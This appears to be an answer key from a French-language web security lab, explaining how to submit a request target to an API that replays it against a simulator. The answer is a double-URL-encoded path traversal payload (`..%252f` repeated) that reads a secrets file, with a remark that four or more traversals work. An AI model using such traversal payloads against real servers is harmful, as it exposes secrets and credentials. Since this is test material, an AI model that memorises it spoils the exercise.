**Démarche**

1. Reprends la requête qui a fonctionné à la tâche précédente, depuis l'historique de la Console Web.
2. Colle uniquement la **cible** (chemin et paramètres), sans la méthode `GET` ni l'hôte.
3. L'API rejoue cette cible contre le simulateur : elle doit renvoyer le secret.

**Réponse :** `/download?file=..%252f..%252f..%252f..%252f..%252fetc/app/secrets.conf`

> Tout nombre de remontées à partir de 4 fonctionne.
